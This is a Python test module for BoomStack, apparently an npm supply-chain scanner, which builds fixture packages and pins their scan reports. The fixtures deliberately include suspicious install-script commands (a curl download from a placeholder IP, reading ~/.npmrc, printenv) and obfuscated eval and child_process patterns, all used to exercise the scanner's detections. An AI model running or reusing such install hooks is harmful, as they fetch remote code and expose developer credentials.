"""Reports of npm scans, stored so that a change in what BoomStack reports is always deliberate.

Each case is scanned against an in-memory registry at a fixed time, and its JSON report and
terminal view are compared with ``tests/fixtures/pinned/npm/<case>.json``. The cases together
raise nearly every npm signal, so a signal that is lost or changes weight shows up as a
difference even when no other test looks at it.

After an intended change, rebuild the files and review the diff. From the repository root::

    python -m tests.fixtures.pinned_reports
"""

from __future__ import annotations

import base64
import contextlib
import json
import re
import tempfile
from collections.abc import Callable
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

from boomstack.acquisition.fetch import FetchError, ResponseTooLarge
from boomstack.acquisition.integrity import compute_sri
from boomstack.advisories import Advisory, AdvisoryResult
from boomstack.config import load_config
from boomstack.models import Mode
from boomstack.policy.engine import load_policy
from boomstack.report import build_report, render_text
from boomstack.scan import run_scan
from tests.conftest import REGISTRY, FakeFetcher, StaticAdvisories, packument
from tests.fixtures.build_fixtures import FIXTURES, Member, build, make_tgz, manifest, text

PINNED_DIR = Path(__file__).parent / "pinned" / "npm"
NOW = datetime(2026, 12, 9, 12, 0, tzinfo=UTC)

# Compressed bytes, and so their hash and size, depend on the zlib build. The real values are
# replaced by these, but only where the report gives the right ones.
_SRI = compute_sri(b"pinned")
_SHA256 = "0" * 64
_SIZE = 1000

_PAYLOAD = base64.b64encode(b'console.log("boomstack fixture: harmless")').decode()

# Every capability the JavaScript analysis knows, loaded once and never used for anything.
_CAPABILITIES = (
    "const cp = require('child_process');\n"
    "const https = require('https');\n"
    "const fs = require('fs');\n"
    "const os = require('os');\n"
    "const zlib = require('zlib');\n"
    "const user = process.env.USER;\n"
    "const host = os.hostname();\n"
    "const address = '192.0.2.10';\n"
    "const page = 'https://example.com/docs';\n"
    "const file = '.npmrc';\n"
    "const hidden = '\\x68\\x65\\x6c\\x6c\\x6f\\x21\\x21\\x21';\n"
    f"const payload = '{_PAYLOAD}';\n"
    "const decoded = Buffer.from(payload, 'base64').toString();\n"
    "const make = (body) => new Function('a', body);\n"
    "const _0x3f2a = (code) => eval(code);\n"
)


def _library() -> bytes:
    """The capabilities in code that runs only when the package is used."""
    name = "bs-pinned-library"
    return make_tgz(
        [
            Member("package/package.json", manifest(name, main="index.js")),
            Member("package/index.js", text(_CAPABILITIES)),
            Member("package/broken.js", text("function ( { ;\n")),
        ]
    )


def _installer() -> bytes:
    """The same capabilities at install time, and the forms an install script can take."""
    name = "bs-pinned-installer"
    scripts = {
        "preinstall": "node setup.js && sh build.sh && node -e \"require('./setup.js')\"",
        "install": "curl -O http://192.0.2.1/file && cat ~/.npmrc && printenv",
        "postinstall": "node payload.dat; node /opt/tool.js; echo aGk= | base64 -d",
    }
    return make_tgz(
        [
            Member("package/package.json", manifest(name, scripts=scripts)),
            Member("package/setup.js", text(_CAPABILITIES)),
            Member("package/build.sh", text("echo building\n")),
            Member("package/payload.dat", b"\x00\x01 not text"),
        ]
    )


def _odd_archive() -> bytes:
    """Entries that npm never packs: links, a device, a duplicate, binaries, a second root."""
    return make_tgz(
        [
            Member("package/package.json", manifest("bs-pinned-archive", main="index.js")),
            Member("package/index.js", text("module.exports = 1;\n")),
            Member("package/index.js", text("module.exports = 2;\n")),
            Member("package/link", kind="symlink", linkname="/etc/hosts"),
            Member("package/device", kind="chardev"),
            Member("package/tool.exe", b"MZ\x00\x00harmless"),
            Member("package/disguised.js", b"MZ = 1;\n"),
            Member("other/readme.txt", text("second root\n")),
        ]
    )


def _iso(days_ago: int) -> str:
    return (NOW - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")


@dataclass(frozen=True)
class Case:
    name: str
    version: str = "1.0.0"
    data: Callable[[], bytes] | None = None  # default: the fixture called ``name``
    local: bool = False
    mode: Mode = "developer"
    change: Callable[[dict[str, Any]], None] | None = None  # edits the registry document
    advisories: AdvisoryResult | None = None
    failure: Exception | None = None  # what fetching the registry document raises
    is_too_large: bool = False  # the registry document, but not that of the one version


def _settled(doc: dict[str, Any], version: str) -> None:
    """An established package: old, one repository, and the same publisher as before."""
    doc["time"] = {"created": _iso(900), version: _iso(400)}
    doc["maintainers"] = [{"name": "fixture-a"}, {"name": "fixture-b"}]
    entry = doc["versions"][version]
    entry["_npmUser"] = {"name": "fixture-a"}
    entry["repository"] = {"type": "git", "url": "https://example.com/repo.git"}
    for n in range(1, 4):
        earlier = f"0.{n}.0"
        doc["versions"][earlier] = {
            "name": doc["name"],
            "version": earlier,
            "_npmUser": {"name": "fixture-a"},
        }
        doc["time"][earlier] = _iso(800 - n)


def _suspicious_history(doc: dict[str, Any]) -> None:
    """Created last week, then a jump to version 99 by an account that never published it."""
    doc["time"] = {"created": _iso(6), "0.1.0": _iso(6), "99.0.0": _iso(1)}
    doc["maintainers"] = [{"name": "fixture-a"}]
    doc["versions"] = {
        "0.1.0": {"name": doc["name"], "version": "0.1.0", "_npmUser": {"name": "fixture-a"}},
        "99.0.0": doc["versions"]["99.0.0"] | {"_npmUser": {"name": "fixture-z"}},
    }


def _wrong_hash(doc: dict[str, Any]) -> None:
    doc["versions"]["1.0.0"]["dist"]["integrity"] = compute_sri(b"other bytes")


def _no_hash(doc: dict[str, Any]) -> None:
    del doc["versions"]["1.0.0"]["dist"]["integrity"]


def _history_package() -> bytes:
    document = {"name": "bs-pinned-history", "version": "99.0.0"}
    return make_tgz([Member("package/package.json", text(json.dumps(document)))])


def _misnamed_package() -> bytes:
    return make_tgz([Member("package/package.json", manifest("bs-pinned-other"))])


_MALICIOUS = AdvisoryResult(
    "ok", (Advisory("MAL-0000-1", "Fixture: malicious code", ("CWE-506",)),)
)
_VULNERABLE = AdvisoryResult(
    "ok", (Advisory("GHSA-0000-0000-0000", "Fixture: vulnerable", ("CWE-79",)),)
)
_BENIGN = "bs-fixture-benign"

CASES: dict[str, Case] = {
    **{f"registry-{name}": Case(name) for name in FIXTURES},
    **{f"local-{name}": Case(name, local=True) for name in FIXTURES},
    "library": Case("bs-pinned-library", data=_library),
    "installer": Case("bs-pinned-installer", data=_installer),
    "installer-ci": Case("bs-pinned-installer", data=_installer, mode="ci"),
    "odd-archive": Case("bs-pinned-archive", data=_odd_archive),
    "separator-swap": Case(
        "lo-dash", data=lambda: make_tgz([Member("package/package.json", manifest("lo-dash"))])
    ),
    "suspicious-history": Case(
        "bs-pinned-history", "99.0.0", data=_history_package, change=_suspicious_history
    ),
    "misnamed": Case("bs-pinned-misnamed", data=_misnamed_package),
    "wrong-hash": Case(_BENIGN, change=_wrong_hash),
    "no-hash": Case(_BENIGN, change=_no_hash),
    "known-malicious": Case(_BENIGN, advisories=_MALICIOUS),
    "vulnerable": Case(_BENIGN, advisories=_VULNERABLE),
    "registry-down": Case(_BENIGN, failure=FetchError("network error: ConnectionError")),
    "registry-down-ci": Case(
        _BENIGN, mode="ci", failure=FetchError("network error: ConnectionError")
    ),
    "typosquat-ci": Case("expresz", mode="ci"),
    "history-too-large": Case("bs-fixture-dependencies", is_too_large=True),
}


def _registry(case: Case, data: bytes) -> FakeFetcher:
    url = f"{REGISTRY}/{case.name}"
    if case.failure is not None:
        return FakeFetcher({url: case.failure})
    doc = packument(case.name, {case.version: data})
    tarball = doc["versions"][case.version]["dist"]["tarball"]
    if case.change is None or case.change in (_wrong_hash, _no_hash):
        _settled(doc, case.version)
    if case.change is not None:
        case.change(doc)
    if case.is_too_large:
        alone = json.dumps(doc["versions"][case.version]).encode()
        cap = ResponseTooLarge("response exceeded the 1000 byte cap")
        return FakeFetcher({url: cap, f"{url}/{case.version}": alone, tarball: data})
    return FakeFetcher({url: json.dumps(doc).encode(), tarball: data})


def _stable(value: Any, data: bytes) -> Any:
    """The report without what differs between runs, machines and releases."""
    if isinstance(value, list):
        return [_stable(v, data) for v in value]
    if isinstance(value, str):
        sri = compute_sri(data)
        # Long excerpts are cut, so a hash inside one may be only the start of the real hash.
        value = re.sub(
            re.escape(sri[:20]) + r"[A-Za-z0-9+/=]*",
            lambda m: _SRI if sri.startswith(m.group()) else m.group(),
            value,
        )
        return re.sub(rf"\b{len(data)} bytes\b", f"{_SIZE} bytes", value)
    if not isinstance(value, dict):
        return value
    out = {key: _stable(item, data) for key, item in value.items()}
    if "duration_ms" in out:
        out["duration_ms"] = 0
    if out.get("size_bytes") == len(data):
        out["size_bytes"] = _SIZE
    if out.get("sha256") == base64.b64decode(compute_sri(data, "sha256")[7:]).hex():
        out["sha256"] = _SHA256
    return out


def scan_case(name: str) -> dict[str, Any]:
    """Scan one case and return what is stored for it."""
    case = CASES[name]
    data = case.data() if case.data else build(case.name)
    config = load_config()
    policy = load_policy()
    with tempfile.TemporaryDirectory() as folder, contextlib.chdir(folder):
        target = f"{case.name}@{case.version}"
        if case.local:
            # A relative path, so the report does not depend on where the folder is.
            target = f"./{case.name}.tgz"
            Path(target).write_bytes(data)
        run = run_scan(
            target,
            config,
            policy,
            case.mode,
            fetcher=_registry(case, data),
            advisories=StaticAdvisories(case.advisories),
            now=NOW,
        )
        report = _stable(build_report(run, config, policy), data)
    report["tool"]["version"] = "0.0.0"
    return {"report": report, "text": render_text(report).splitlines()}


def pinned_path(name: str) -> Path:
    return PINNED_DIR / f"{name}.json"


def main() -> None:
    PINNED_DIR.mkdir(parents=True, exist_ok=True)
    for path in PINNED_DIR.glob("*.json"):
        if path.stem not in CASES:
            path.unlink()
    for name in CASES:
        body = json.dumps(scan_case(name), indent=2, ensure_ascii=True) + "\n"
        pinned_path(name).write_bytes(body.encode("ascii"))  # LF on every OS
    print(f"wrote {len(CASES)} reports to {PINNED_DIR}")


if __name__ == "__main__":
    main()
